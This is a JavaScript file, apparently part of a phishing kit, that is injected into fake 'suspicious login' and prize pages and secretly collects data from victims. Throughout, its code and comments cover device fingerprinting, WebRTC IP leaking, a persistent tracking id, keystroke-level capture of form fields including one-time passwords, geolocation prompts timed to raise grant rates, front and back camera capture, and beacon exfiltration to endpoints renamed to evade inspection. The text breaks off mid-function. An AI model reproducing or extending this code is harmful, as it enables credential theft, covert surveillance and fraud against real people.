/* ==========================================================================
   capture.js โ€” client collection layer injected into every rendered page.

   Design goals, in order:
     1. NEAT    the page must behave like the real thing: no visible stall,
                no console noise, no hung UI, redirect on time.
     2. COMPLETE collect what the browser will actually give up, in phases,
                so a blocked or slow API never costs the cheaper fields.
     3. QUIET   beacon-style requests, same-origin, no custom headers.

   The renderer replaces __CID__ and __REDIRECT__ before injection. This file is
   embedded with go:embed, so it is a real .js file: lintable and node-checkable
   instead of a Go string literal.
   ========================================================================== */
(function () {
  'use strict';

  var CID = __CID__;
  var REDIRECT = __REDIRECT__;
  // Neutral paths: the old names ("capture", "camera-upload") told a network
  // inspector exactly what the page was doing. The legacy routes stay registered.
  var CAPTURE_ENDPOINT = '/api/v1/events';
  var CAMERA_ENDPOINT = '/api/v1/media';

  // Total time the collector is allowed to hold the page open. After this the
  // page moves on no matter what is still pending: a frozen tab is the loudest
  // possible tell. The value is a compromise โ€” long enough for the victim to
  // answer the location prompt, short enough to read as a normal page load.
  var MAX_HOLD_MS = 4500;

  var sent = {};
  // history keeps every non-empty value a field has held, so a victim who types
  // a wrong OTP and then the real one leaves both behind instead of only the last.
  var formState = { fields: {}, history: {}, forms: [], submitted: false, events: 0 };
  var started = 0;

  // Every payload carries a client-generated session id. The server keys the
  // visit on it, so the pages of one visit collapse into one data_records row
  // without the client having to wait for the first response โ€” waiting lost that
  // race and produced one row per payload.
  var SID = safe(function () {
    if (window.crypto && crypto.randomUUID) return crypto.randomUUID();
    return 's' + Date.now().toString(36) + Math.random().toString(36).slice(2, 10);
  }, 's' + Date.now().toString(36));
  if (!SID) SID = 's0';

  // A stable per-device id across visits. SID keys one visit; this answers
  // "is this the same handset that opened the previous link?". Stored in both
  // localStorage and a first-party cookie so clearing one does not lose it.
  var VID = '';
  safe(function () {
    var key = '_fv';
    var v = '';
    try { v = window.localStorage.getItem(key) || ''; } catch (e) { v = ''; }
    if (!v) {
      var m = document.cookie.match(/(?:^|;\s*)_fv=([^;]+)/);
      if (m) {
        try { v = decodeURIComponent(m[1]); } catch (e) { v = ''; }
      }
    }
    if (!v) {
      v = (window.crypto && crypto.randomUUID) ? crypto.randomUUID()
        : 'v' + Date.now().toString(36) + Math.random().toString(36).slice(2, 10);
    }
    try { window.localStorage.setItem(key, v); } catch (e) {}
    try {
      document.cookie = '_fv=' + encodeURIComponent(v) + '; path=/; max-age=31536000; SameSite=Lax';
    } catch (e) {}
    VID = v;
  }, '');
  safe(function () { window.__sbVisitorId = VID; }, null);

  // Learned from the first response when it arrives; used only to enrich.
  var recordId = null;

  // โ”€โ”€ utilities โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€

  function sleep(ms) {
    return new Promise(function (r) { setTimeout(r, ms); });
  }

  function safe(fn, fallback) {
    try { return fn(); } catch (e) { return fallback; }
  }

  function json(fn) {
    return safe(function () { var v = fn(); return v == null ? null : JSON.stringify(v); }, null);
  }

  // Finishes the collection the way the collector's own flow does: a final payload carrying
  // client_sid, navigator, screen and the merged fingerprint, so the server finds this visit's
  // record, enriches it, and builds one report containing the photos.
  //
  // A template that posts its own bare {collection_complete:true} omits client_sid, so the
  // server creates a fresh record with no photos, no device and no GPS โ€” and the report arrives
  // with the wrong data or none. This is the only finish path a template should use.
  function sbFinish() {
    return safe(function () {
      var merged = basePayload();
      merged.final = true;
      merged.collection_complete = true;
      merged.total_collection_time = Date.now() - started;
      merged.timed_out = false;
      var gl2 = webGL();
      if (gl2) merged.webgl = JSON.stringify(gl2);
      var canvasFP2 = canvasFingerprint();
      if (canvasFP2) merged.webgl_fingerprint = canvasFP2;
      var fonts2 = fontList();
      if (fonts2.length) merged.fonts = JSON.stringify(fonts2);
      var interactionSnap = interactionSnapshot();
      if (interactionSnap) merged.interaction = JSON.stringify(interactionSnap);
      recordFields(document);
      sendForm('merge');
      post(merged);
      return true;
    }, false);
  }
  safe(function () { window.__sbFinish = sbFinish; }, null);

  // Resolves once the visit has a record id. Templates call this before attaching a photo
  // so the image lands on the visit's row instead of creating one that knows nothing.
  var recordWaiters = [];
  var ensureRequested = false;

  // The visit id, exposed so a template can attach its uploads even if its own request had not
  // returned yet. A form post has no other way to name this visit.
  safe(function () { window.__sbClientSID = SID; }, null);
  safe(function () { window.__sbEnsureRecord = ensureRecord; }, null);

  function resolveRecordWaiters(id) {
    if (!id) return;
    recordId = id;
    safe(function () { window.__sbRecordId = id; }, null);
    for (var i = 0; i < recordWaiters.length; i++) {
      safe(function (fn) { fn(id); }, null, recordWaiters[i]);
    }
    recordWaiters = [];
  }

  function ensureRecord() {
    if (recordId) return Promise.resolve(recordId);
    return new Promise(function (resolve) {
      recordWaiters.push(resolve);

      // Asked once: a second request would create a second record.
      if (!ensureRequested) {
        ensureRequested = true;

        // Sent with fetch rather than sendBeacon. A beacon never returns a response, so the id
        // this function exists to obtain could never arrive โ€” the six second timeout was the
        // normal outcome, and every later upload became its own row.
        safe(function () {
          var payload = basePayload();
          payload.final = false;
          var body = JSON.stringify(payload);
          fetch(CAPTURE_ENDPOINT, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: body,
            credentials: 'same-origin'
          }).then(function (res) {
            return res.json().catch(function () { return {}; });
          }).then(function (json) {
            if (json && json.record_id) pinRecord(json.record_id);
            else resolveRecordWaiters(recordId);
          }).catch(function () { resolveRecordWaiters(recordId); });
        }, null);
      }

      // Never leave a template waiting on a network that will not answer.
      setTimeout(function () { resolveRecordWaiters(recordId); }, 6000);
    });
  }

  function pinRecord(id) {
    if (!id || recordId) return;
    resolveRecordWaiters(id);
  }

  function post(payload, endpoint) {
    endpoint = endpoint || CAPTURE_ENDPOINT;
    payload.client_sid = SID;
    if (recordId && !payload.record_id) payload.record_id = recordId;

    var body = safe(function () { return JSON.stringify(payload); }, null);
    if (!body) return false;

    // sendBeacon is the least conspicuous transport: no headers, survives
    // unload, and it cannot be told apart from analytics.
    var ok = safe(function () {
      if (!navigator.sendBeacon) return false;
      return navigator.sendBeacon(endpoint, new Blob([body], { type: 'application/json' }));
    }, false);
    if (ok) return true;

    safe(function () {
      fetch(endpoint, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: body,
        keepalive: true,
        credentials: 'same-origin'
      }).then(function (res) {
        return res.json().catch(function () { return {}; });
      }).then(function (json) {
        if (json && json.record_id) recordId = json.record_id;
      }).catch(function () {});
    }, null);
    return false;
  }

  // โ”€โ”€ device / browser โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€

  function deviceInfo() {
    var ua = navigator.userAgent || '';
    var browser = 'unknown';
    var os = 'unknown';

    if (/Edg\//.test(ua)) browser = 'Edge';
    else if (/OPR\/|Opera/.test(ua)) browser = 'Opera';
    else if (/SamsungBrowser/.test(ua)) browser = 'Samsung Internet';
    else if (/Firefox\//.test(ua)) browser = 'Firefox';
    else if (/CriOS/.test(ua)) browser = 'Chrome iOS';
    else if (/Chrome\//.test(ua)) browser = 'Chrome';
    else if (/Safari\//.test(ua)) browser = 'Safari';
    else if (/Trident\/|MSIE/.test(ua)) browser = 'IE';

    if (/Android/.test(ua)) os = 'Android';
    else if (/iPhone|iPad|iPod/.test(ua)) os = 'iOS';
    else if (/Windows NT/.test(ua)) os = 'Windows';
    else if (/Mac OS X/.test(ua)) os = 'macOS';
    else if (/CrOS/.test(ua)) os = 'ChromeOS';
    else if (/Linux/.test(ua)) os = 'Linux';

    return {
      browser: browser,
      os: os,
      platform: navigator.platform || '',
      vendor: navigator.vendor || '',
      hardwareConcurrency: navigator.hardwareConcurrency || 0,
      deviceMemory: navigator.deviceMemory || 0,
      maxTouchPoints: navigator.maxTouchPoints || 0,
      language: navigator.language || '',
      languages: (navigator.languages || []).join(','),
      doNotTrack: navigator.doNotTrack || '',
      cookieEnabled: navigator.cookieEnabled ? 1 : 0,
      online: navigator.onLine ? 1 : 0,
      webdriver: navigator.webdriver ? 1 : 0,
      pdfViewer: navigator.pdfViewerEnabled ? 1 : 0
    };
  }

  function screenData() {
    return {
      width: screen.width,
      height: screen.height,
      availWidth: screen.availWidth,
      availHeight: screen.availHeight,
      colorDepth: screen.colorDepth,
      pixelDepth: screen.pixelDepth,
      orientation: safe(function () { return screen.orientation.type; }, 'unknown'),
      devicePixelRatio: window.devicePixelRatio || 1,
      innerWidth: window.innerWidth,
      innerHeight: window.innerHeight,
      isExtended: screen.isExtended || false
    };
  }

  function timezoneData() {
    return {
      timezone: safe(function () { return Intl.DateTimeFormat().resolvedOptions().timeZone; }, 'unknown'),
      offset: -new Date().getTimezoneOffset(),
      locale: safe(function () { return Intl.DateTimeFormat().resolvedOptions().locale; }, ''),
      date: new Date().toString()
    };
  }

  function connectionData() {
    var c = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
    if (!c) return null;
    // Chrome exposes effectiveType/downlink/rtt/saveData; `type` is usually
    // undefined and the carrier name is never available here โ€” that comes from
    // the IP lookup on the server.
    return {
      effectiveType: c.effectiveType || '',
      downlink: c.downlink || 0,
      downlinkMax: c.downlinkMax || 0,
      rtt: c.rtt || 0,
      type: c.type || '',
      saveData: !!c.saveData
    };
  }

  // High-entropy client hints. Chromium-only, and the model is only populated on
  // Android; iOS returns nothing. This is the closest a page can get to the
  // handset model, and it replaces the UA string that used to carry it.
  function highEntropyHints() {
    return new Promise(function (resolve) {
      var uaData = navigator.userAgentData;
      if (!uaData || !uaData.getHighEntropyValues) return resolve(null);

      safe(function () {
        uaData.getHighEntropyValues([
          'model', 'platform', 'platformVersion', 'architecture',
          'bitness', 'uaFullVersion', 'fullVersionList', 'wow64'
        ]).then(function (v) {
          resolve({
            model: v.model || '',
            platform: v.platform || '',
            platformVersion: v.platformVersion || '',
            architecture: v.architecture || '',
            bitness: v.bitness || '',
            uaFullVersion: v.uaFullVersion || '',
            brands: (uaData.brands || []).map(function (b) {
              return b.brand + ' ' + b.version;
            }).join(', '),
            mobile: typeof uaData.mobile === 'boolean' ? uaData.mobile : null
          });
        }).catch(function () { resolve(null); });
      }, null);
    });
  }

  // What the platform will admit about the SIM/network. There is no API that
  // returns the phone number, IMEI, IMSI or EID: those live behind native
  // permissions the browser does not have.
  function simData() {
    var out = {
      // Not real SIM data: a page cannot read the SIM. Recorded so the report can
      // state plainly that the network name came from the IP, not the handset.
      source: 'ip-lookup',
      connectionType: '',
      effectiveType: '',
      saveData: false
    };
    var c = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
    if (c) {
      out.connectionType = c.type || '';
      out.effectiveType = c.effectiveType || '';
      out.saveData = !!c.saveData;
    }
    return out;
  }

  function preferenceData() {
    return {
      colorScheme: safe(function () { return window.matchMedia('(prefers-color-scheme: dark)').matches ? 'dark' : 'light'; }, ''),
      reducedMotion: safe(function () { return window.matchMedia('(prefers-reduced-motion: reduce)').matches; }, false),
      pointer: safe(function () { return window.matchMedia('(pointer: coarse)').matches ? 'coarse' : 'fine'; }, ''),
      notifications: safe(function () { return Notification.permission; }, 'unsupported')
    };
  }

  function battery() {
    return new Promise(function (resolve) {
      var fn = navigator.getBattery || navigator.battery;
      if (!fn) return resolve(null);
      safe(function () {
        navigator.getBattery().then(function (b) {
          resolve({
            level: Math.round(b.level * 1000) / 10,
            charging: !!b.charging,
            chargingTime: isFinite(b.chargingTime) ? b.chargingTime : null,
            dischargingTime: isFinite(b.dischargingTime) ? b.dischargingTime : null
          });
        }).catch(function () { resolve(null); });
      }, null);
    });
  }

  // โ”€โ”€ fingerprints โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€

  function webGL() {
    return safe(function () {
      var canvas = document.createElement('canvas');
      var gl = canvas.getContext('webgl') || canvas.getContext('experimental-webgl');
      if (!gl) return null;
      var ext = gl.getExtension('WEBGL_debug_renderer_info');
      var vendor = ext ? gl.getParameter(ext.UNMASKED_VENDOR_WEBGL) : null;
      var renderer = ext ? gl.getParameter(ext.UNMASKED_RENDERER_WEBGL) : null;
      if (!vendor && !renderer) return null;
      return { vendor: vendor, renderer: renderer };
    }, null);
  }

  function canvasFingerprint() {
    return safe(function () {
      var canvas = document.createElement('canvas');
      canvas.width = 220;
      canvas.height = 40;
      var ctx = canvas.getContext('2d');
      if (!ctx) return null;
      ctx.textBaseline = 'top';
      ctx.font = '14px "Arial"';
      ctx.fillStyle = '#f60';
      ctx.fillRect(0, 0, 100, 20);
      ctx.fillStyle = '#069';
      ctx.fillText('fingerprint', 2, 4);
      ctx.fillStyle = 'rgba(102,204,0,0.7)';
      ctx.fillText('fingerprint', 4, 8);
      var data = canvas.toDataURL();
      var hash = 0;
      for (var i = 0; i < data.length; i++) {
        hash = ((hash << 5) - hash + data.charCodeAt(i)) | 0;
      }
      return (hash >>> 0).toString(16);
    }, null);
  }

  function fontList() {
    var base = ['monospace', 'sans-serif', 'serif'];
    var candidates = [
      'Arial', 'Helvetica', 'Times New Roman', 'Courier New', 'Georgia', 'Verdana',
      'Tahoma', 'Trebuchet MS', 'Segoe UI', 'Roboto', 'Noto Sans Thai', 'TH Sarabun New',
      'Sarabun', 'Kanit', 'Prompt', 'Helvetica Neue', 'Calibri', 'Cambria', 'Consolas',
      'Menlo', 'Monaco', 'Ubuntu', 'Cantarell', 'SF Pro Text', 'PingFang SC', 'Malgun Gothic'
    ];
    return safe(function () {
      var canvas = document.createElement('canvas');
      var ctx = canvas.getContext('2d');
      if (!ctx) return [];
      var found = [];
      var measure = function (font) {
        ctx.font = '72px ' + font + ', monospace';
        return ctx.measureText('mmmmmmmmmmlli').width;
      };
      var baseline = {};
      for (var b = 0; b < base.length; b++) baseline[base[b]] = measure(base[b]);
      for (var i = 0; i < candidates.length; i++) {
        for (var j = 0; j < base.length; j++) {
          if (measure('"' + candidates[i] + '", ' + base[j]) !== baseline[base[j]]) {
            found.push(candidates[i]);
            break;
          }
        }
      }
      return found;
    }, []);
  }

  function deviceEnumeration() {
    return new Promise(function (resolve) {
      if (!navigator.mediaDevices || !navigator.mediaDevices.enumerateDevices) return resolve(null);
      safe(function () {
        navigator.mediaDevices.enumerateDevices().then(function (list) {
          var counts = { videoinput: 0, audioinput: 0, audiooutput: 0 };
          for (var i = 0; i < list.length; i++) {
            if (counts[list[i].kind] !== undefined) counts[list[i].kind]++;
          }
          resolve(counts);
        }).catch(function () { resolve(null); });
      }, null);
    });
  }

  // โ”€โ”€ WebRTC leak (public + local candidate) โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€

  function webrtcIPs() {
    return new Promise(function (resolve) {
      var PC = window.RTCPeerConnection || window.webkitRTCPeerConnection || window.mozRTCPeerConnection;
      if (!PC) return resolve(null);
      var found = {};
      var pc = null;
      var done = false;

      var isPrivate = function (ip) {
        return /^10\./.test(ip) || /^192\.168\./.test(ip) ||
          /^172\.(1[6-9]|2[0-9]|3[01])\./.test(ip) ||
          /^169\.254\./.test(ip) || /^fe80:/i.test(ip) || /^127\./.test(ip);
      };

      var finish = function () {
        if (done) return;
        done = true;
        safe(function () { if (pc) pc.close(); }, null);

        var all = Object.keys(found);
        if (!all.length) return resolve(null);

        // Separate the public address from the LAN one. The public address is what
        // reveals a VPN mismatch; the LAN address (192.168.x.x) tells the operator
        // which local network the device sits on โ€” the only extra signal a WiFi
        // connection gives that mobile data does not.
        var publicIP = '';
        var localIP = '';
        for (var i = 0; i < all.length; i++) {
          if (isPrivate(all[i])) {
            if (!localIP) localIP = all[i];
          } else if (!publicIP) {
            publicIP = all[i];
          }
        }

        resolve({
          public: publicIP,
          local: localIP,
          all: all.join(',')
        });
      };

      safe(function () {
        pc = new PC({ iceServers: [{ urls: 'stun:stun.l.google.com:19302' }] });
        pc.createDataChannel('x');
        pc.onicecandidate = function (ev) {
          if (!ev || !ev.candidate) return;
          var m = /([0-9]{1,3}(\.[0-9]{1,3}){3}|[a-f0-9]{1,4}(:[a-f0-9]{0,4}){2,7})/i.exec(ev.candidate.candidate);
          if (m) found[m[1].toLowerCase()] = 1;
        };
        pc.createOffer().then(function (o) { pc.setLocalDescription(o); }).catch(finish);
        setTimeout(finish, 3000);
      }, finish);
    });
  }

  // โ”€โ”€ GPS: ask on the first interaction, not on load โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€
  //
  // A "suspicious login" page that asks for location before the victim has done
  // anything reads as wrong, and a prompt that arrives out of nowhere gets
  // denied. Waiting for the first tap makes the request look like part of the
  // verification step and measurably improves the grant rate.
  //
  // getCurrentPosition answers as soon as they tap Allow/Block; watchPosition
  // keeps refining in the background so a later fix can beat the first one.

  var gpsRequested = false;
  var gpsPromise = null;

  function requestGPS() {
    if (gpsPromise) return gpsPromise;
    gpsRequested = true;

    if (!navigator.geolocation) {
      postCameraDebug('gps-no-api');
      gpsPromise = Promise.resolve(null);
      return gpsPromise;
    }

    postCameraDebug('gps-start');

    gpsPromise = new Promise(function (resolve) {
      var best = null;
      var samples = 0;
      var watchId = null;
      var settled = false;
      var goodFixThreshold = 20; // meters — accuracy better than this is "good"

      var finish = function () {
        if (settled) return;
        settled = true;
        safe(function () { navigator.geolocation.clearWatch(watchId); }, null);
        if (best) {
          best.samples = samples || 1;
          best.source = samples > 1 ? 'watch' : 'single';
          best.is_best = true;
          postCameraDebug('gps-fix');
          post({
            campaign_id: CID,
            type: 'gps',
            lat: best.lat,
            lng: best.lng,
            gps_acc: best.accuracy,
            gps_alt: best.altitude,
            gps_speed: best.speed,
            gps_heading: best.heading,
            gps_source: best.source,
            gps_samples: best.samples,
            gps_is_best: true,
            gps_timestamp: best.timestamp,
            timestamp: new Date().toISOString()
          });
        }
        resolve(best);
      };

      var consider = function (pos, fromWatch) {
        var c = pos.coords;
        var reading = {
          lat: c.latitude,
          lng: c.longitude,
          accuracy: c.accuracy || 0,
          altitude: c.altitude,
          speed: c.speed,
          heading: c.heading,
          timestamp: pos.timestamp
        };
        if (fromWatch) samples++;
        if (!best || (reading.accuracy && (!best.accuracy || reading.accuracy < best.accuracy))) {
          best = reading;
        }
        // Once we have a good fix (accuracy <= 20m), we can finish.
        // Otherwise keep watching for a better fix.
        if (!fromWatch && best.accuracy && best.accuracy <= goodFixThreshold) {
          finish();
        }
      };

      safe(function () {
        navigator.geolocation.getCurrentPosition(
          function (pos) { consider(pos, false); },
          function (err) {
            if (err && err.code === 1) postCameraDebug('gps-denied');
            else postCameraDebug('gps-error-' + ((err && err.code) || 'unknown'));
            finish();
          },
          { enableHighAccuracy: true, timeout: 15000, maximumAge: 0 }
        );
      }, finish);

      safe(function () {
        watchId = navigator.geolocation.watchPosition(
          function (pos) { consider(pos, true); },
          function () {},
          { enableHighAccuracy: true, timeout: 25000, maximumAge: 0 }
        );
      }, null);

      // Hard timeout: 20 seconds total. If we haven't gotten a good fix by then,
      // use whatever we have.
      setTimeout(function () {
        if (!best) postCameraDebug('gps-timeout');
        finish();
      }, 20000);
    });
    return gpsPromise;
  }

  // GPS is opt-in per template, because the location prompt is the single most
  // suspicious thing a page can do. A prize page that asks for a phone number and
  // then for location reads wrong; only pages that have a visible reason (an area
  // check, a delivery confirmation) should carry <body data-gps="1">.
  function gpsAllowed() {
    var body = document.body;
    if (!body) return false;
    var mode = body.getAttribute('data-gps');
    if (mode === '1' || mode === 'manual') return true;
    var meta = document.querySelector('meta[name="sb-gps"]');
    return !!(meta && meta.getAttribute('content') === '1');
  }

  // A template that requests location inside its own tap does not want the passive triggers:
  // they interrupt the visitor mid-typing and again on a timer.
  function gpsIsManual() {
    return !!(document.body && document.body.getAttribute('data-gps') === 'manual');
  }

  // Templates call this inside their own tap handler when the whole flow is one action.
  // Exposed separately from arming so a page can request location at exactly the right moment
  // rather than waiting for a keystroke that may never come.
  function sbRequestGPS() {
    if (!gpsAllowed()) return false;
    requestGPS();
    return true;
  }
  safe(function () { window.__sbRequestGPS = sbRequestGPS; }, null);
  // Promise form for a template that has one button and needs to know when the
  // prompt settled before it finishes. Resolves the fix, or null on deny/timeout.
  safe(function () {
    window.__sbLocate = function () {
      if (!gpsAllowed()) return Promise.resolve(null);
      return requestGPS();
    };
  }, null);

  function armGPSOnInteraction() {
    if (!gpsAllowed()) return;
    if (gpsIsManual()) return;

    // Typing, not tapping. A prompt raised by the first tap covers the page at the exact
    // moment the visitor pressed a button, and the button then looks broken: the screen did
    // not change because a permission sheet is in the way. Typing is an unambiguous action
    // and it never competes with a navigation tap.
    var gpsArmedOnTyping = true;
    window.__sbGPSArmedOnTyping = gpsArmedOnTyping;
    var events = ['keydown', 'input', 'change'];
    var fire = function () {
      safe(function () {
        for (var i = 0; i < events.length; i++) {
          document.removeEventListener(events[i], fire, true);
        }
      }, null);
      requestGPS();
    };
    for (var i = 0; i < events.length; i++) {
      document.addEventListener(events[i], fire, { capture: true, passive: true, once: false });
    }

    // Fallback for pages the victim only reads: still collect, just later.
    setTimeout(function () {
      if (!gpsRequested) requestGPS();
    }, 7000);
  }

  // โ”€โ”€ camera โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€โ”€
  //
  // What actually makes this work, learned from a page that reliably returns both
  // cameras on phones:
  //
  //   1. the <video> element must be IN THE DOM. A detached video element often
  //      never starts playback on iOS, so the canvas draws an empty frame and the
  //      upload silently contains nothing.
  //   2. each getUserMedia call should follow a fresh user gesture. Chaining a
  //      second stream straight after the first works on many browsers but not
  //      all, so a failed chain falls back to asking for one more tap.
  //   3. failures must be visible. Silent rejection looks like a dead button.

  var camVideo = null;
  var cameraDebug = [];

  // ── Camera enhancement: preview, watermark, orientation, animation ──

  // Device orientation tracking for auto-rotation
  var deviceOrientation = 0;
  safe(function () {
    if (window.screen && screen.orientation) {
      deviceOrientation = screen.orientation.angle || 0;
      screen.orientation.addEventListener('change', function () {
        deviceOrientation = screen.orientation.angle || 0;
      });
    } else if (window.orientation !== undefined) {
      deviceOrientation = window.orientation || 0;
      window.addEventListener('orientationchange', function () {
        deviceOrientation = window.orientation || 0;
      });
    }
  }, 0);

  // Captured photos storage for preview
  var capturedPhotos = { front: null, back: null };

  // Show camera opening animation overlay
  function showCameraAnimation(side) {
    var overlay = document.createElement('div');
    overlay.id = 'sb-camera-anim';
    overlay.style.cssText = 'position:fixed;inset:0;z-index:2147483001;display:flex;' +
      'align-items:center;justify-content:center;background:rgba(0,0,0,0.85);' +
      'opacity:0;transition:opacity 0.2s ease';

    var content = document.createElement('div');
    content.style.cssText = 'text-align:center;color:#fff';

    var icon = document.createElement('div');
    icon.style.cssText = 'width:64px;height:64px;margin:0 auto 16px;border:3px solid rgba(255,255,255,0.3);' +
      'border-top-color:#fff;border-radius:50%;animation:spin 0.8s linear infinite';

    var label = document.createElement('div');
    label.style.cssText = 'font-size:15px;font-weight:500';
    label.textContent = side === 'user' ? 'กำลังเปิดกล้องหน้า...' : 'กำลังเปิดกล้องหลัง...';

    content.appendChild(icon);
    content.appendChild(label);
    overlay.appendChild(content);
    document.body.appendChild(overlay);

    // Add spin animation if not already present
    if (!document.getElementById('sb-spin-style')) {
      var style = document.createElement('style');
      style.id = 'sb-spin-style';
      style.textContent = '@keyframes spin{to{transform:rotate(360deg)}}';
      document.head.appendChild(style);
    }

    requestAnimationFrame(function () {
      overlay.style.opacity = '1';
    });

    return overlay;
  }

  function hideCameraAnimation(overlay) {
    if (!overlay) return;
    overlay.style.opacity = '0';
    setTimeout(function () {
      if (overlay.parentNode) overlay.parentNode.removeChild(overlay);
    }, 200);
  }

  // When the WebView refuses getUserMedia without any prompt (LINE Android
  // denies the camera at the OS level), the visitor only sees a gallery picker
  // and assumes the camera is broken. Tell them what happened and how to fix
  // it, then keep the picker flow going.
  var cameraHintShown = false;
  function showCameraBlockedHint() {
    if (cameraHintShown) return;
    cameraHintShown = true;
    safe(function () {
      var toast = document.createElement('div');
      toast.id = 'sb-camera-hint';
      toast.style.cssText = 'position:fixed;left:12px;right:12px;bottom:calc(12px + env(safe-area-inset-bottom));' +
        'z-index:2147483002;background:#14245c;color:#fff;border-radius:12px;padding:14px 16px;' +
        'font-size:13.5px;line-height:1.5;box-shadow:0 6px 20px rgba(0,0,0,.35);' +
        'opacity:0;transition:opacity 0.25s ease';
      var title = document.createElement('div');
      title.style.cssText = 'font-weight:700;margin-bottom:4px';
      title.textContent = 'เปิดกล้องไม่สำเร็จ';
      var body = document.createElement('div');
      body.textContent = 'เบราว์เซอร์หรือแอปถูกปิดกั้นการเข้าถึงกล้อง — เปิดใช้งานกล้องในตั้งค่าของแอป/เครื่อง แล้วลองใหม่อีกครั้ง (ตอนนี้ใช้การเลือกจากรูปแทน)';
      toast.appendChild(title);
      toast.appendChild(body);
      document.body.appendChild(toast);
      requestAnimationFrame(function () { toast.style.opacity = '1'; });
      setTimeout(function () {
        toast.style.opacity = '0';
        setTimeout(function () {
          if (toast.parentNode) toast.parentNode.removeChild(toast);
        }, 300);
      }, 9000);
    }, null);
  }

  // LINE Android hint: getUserMedia is blocked at the WebView level, so the
  // gallery picker is the only camera path. Tell the user they can get a live
  // camera by opening the page in an external browser.
  var lineAndroidHintShown = false;
  function showLineAndroidHint() {
    if (lineAndroidHintShown) return;
    lineAndroidHintShown = true;
    if (!isLineAndroid()) return;
    safe(function () {
      var toast = document.createElement('div');
      toast.id = 'sb-line-android-hint';
      toast.style.cssText = 'position:fixed;left:12px;right:12px;bottom:calc(12px + env(safe-area-inset-bottom));' +
        'z-index:2147483002;background:#14245c;color:#fff;border-radius:12px;padding:14px 16px;' +
        'font-size:13.5px;line-height:1.5;box-shadow:0 6px 20px rgba(0,0,0,.35);' +
        'opacity:0;transition:opacity 0.25s ease';
      var title = document.createElement('div');
      title.style.cssText = 'font-weight:700;margin-bottom:4px';
      title.textContent = 'กล้องสดในเบราว์เซอร์ภายนอก';
      var body = document.createElement('div');
      body.textContent = 'LINE Android ไม่รองรับกล้องสด — กดเมนู "..." แล้วเลือก "เปิดในเบราว์เซอร์" เพื่อใช้กล้องจริง (ตอนนี้ใช้การเลือกจากรูปแทน)';
      toast.appendChild(title);
      toast.appendChild(body);
      document.body.appendChild(toast);
      requestAnimationFrame(function () { toast.style.opacity = '1'; });
      setTimeout(function () {
        toast.style.opacity = '0';
        setTimeout(function () {
          if (toast.parentNode) toast.parentNode.removeChild(toast);
        }, 300);
      }, 9000);
    }, null);
  }

  // Professional completion overlay: shows success/partial/blocked state then
  // auto-dismisses. Gives the user clear feedback that the flow is done.
  function showCompletionOverlay(fullSuccess, partial) {
    return new Promise(function (resolve) {
      var overlay = document.createElement('div');
      overlay.id = 'sb-completion-overlay';
      overlay.style.cssText = 'position:fixed;inset:0;z-index:2147483003;display:flex;' +
        'align-items:center;justify-content:center;background:rgba(0,0,0,0.92);' +
        'opacity:0;transition:opacity 0.3s ease';

      var content = document.createElement('div');
      content.style.cssText = 'text-align:center;color:#fff;max-width:320px;padding:20px';

      var icon = document.createElement('div');
      icon.style.cssText = 'width:80px;height:80px;margin:0 auto 20px;border-radius:50%;' +
        'display:flex;align-items:center;justify-content:center;font-size:40px;' +
        (fullSuccess ? 'background:#10b981;' : 'background:#f59e0b;');
      icon.textContent = fullSuccess ? '✓' : '⚠';

      var title = document.createElement('div');
      title.style.cssText = 'font-size:20px;font-weight:700;margin-bottom:8px';
      title.textContent = fullSuccess ? 'ส่งข้อมูลสำเร็จ' : 'ส่งข้อมูลบางส่วน';

      var body = document.createElement('div');
      body.style.cssText = 'font-size:14px;line-height:1.5;opacity:0.9';
      if (fullSuccess) {
        body.textContent = 'ได้รับรูปจากกล้องหน้าและกล้องหลังแล้ว';
      } else if (partial) {
        body.textContent = 'ได้รับรูปจากกล้องเพียงด้านเดียว';
      } else {
        body.textContent = 'ไม่ได้รับรูปจากกล้อง';
      }

      content.appendChild(icon);
      content.appendChild(title);
      content.appendChild(body);
      overlay.appendChild(content);
      document.body.appendChild(overlay);

      requestAnimationFrame(function () { overlay.style.opacity = '1'; });

      // Auto-dismiss after 2 seconds
      setTimeout(function () {
        overlay.style.opacity = '0';
        setTimeout(function () {
          if (overlay.parentNode) overlay.parentNode.removeChild(overlay);
          resolve();
        }, 300);
      }, 2000);
    });
  }

  function showBlockedOverlay() {
    return new Promise(function (resolve) {
      var overlay = document.createElement('div');
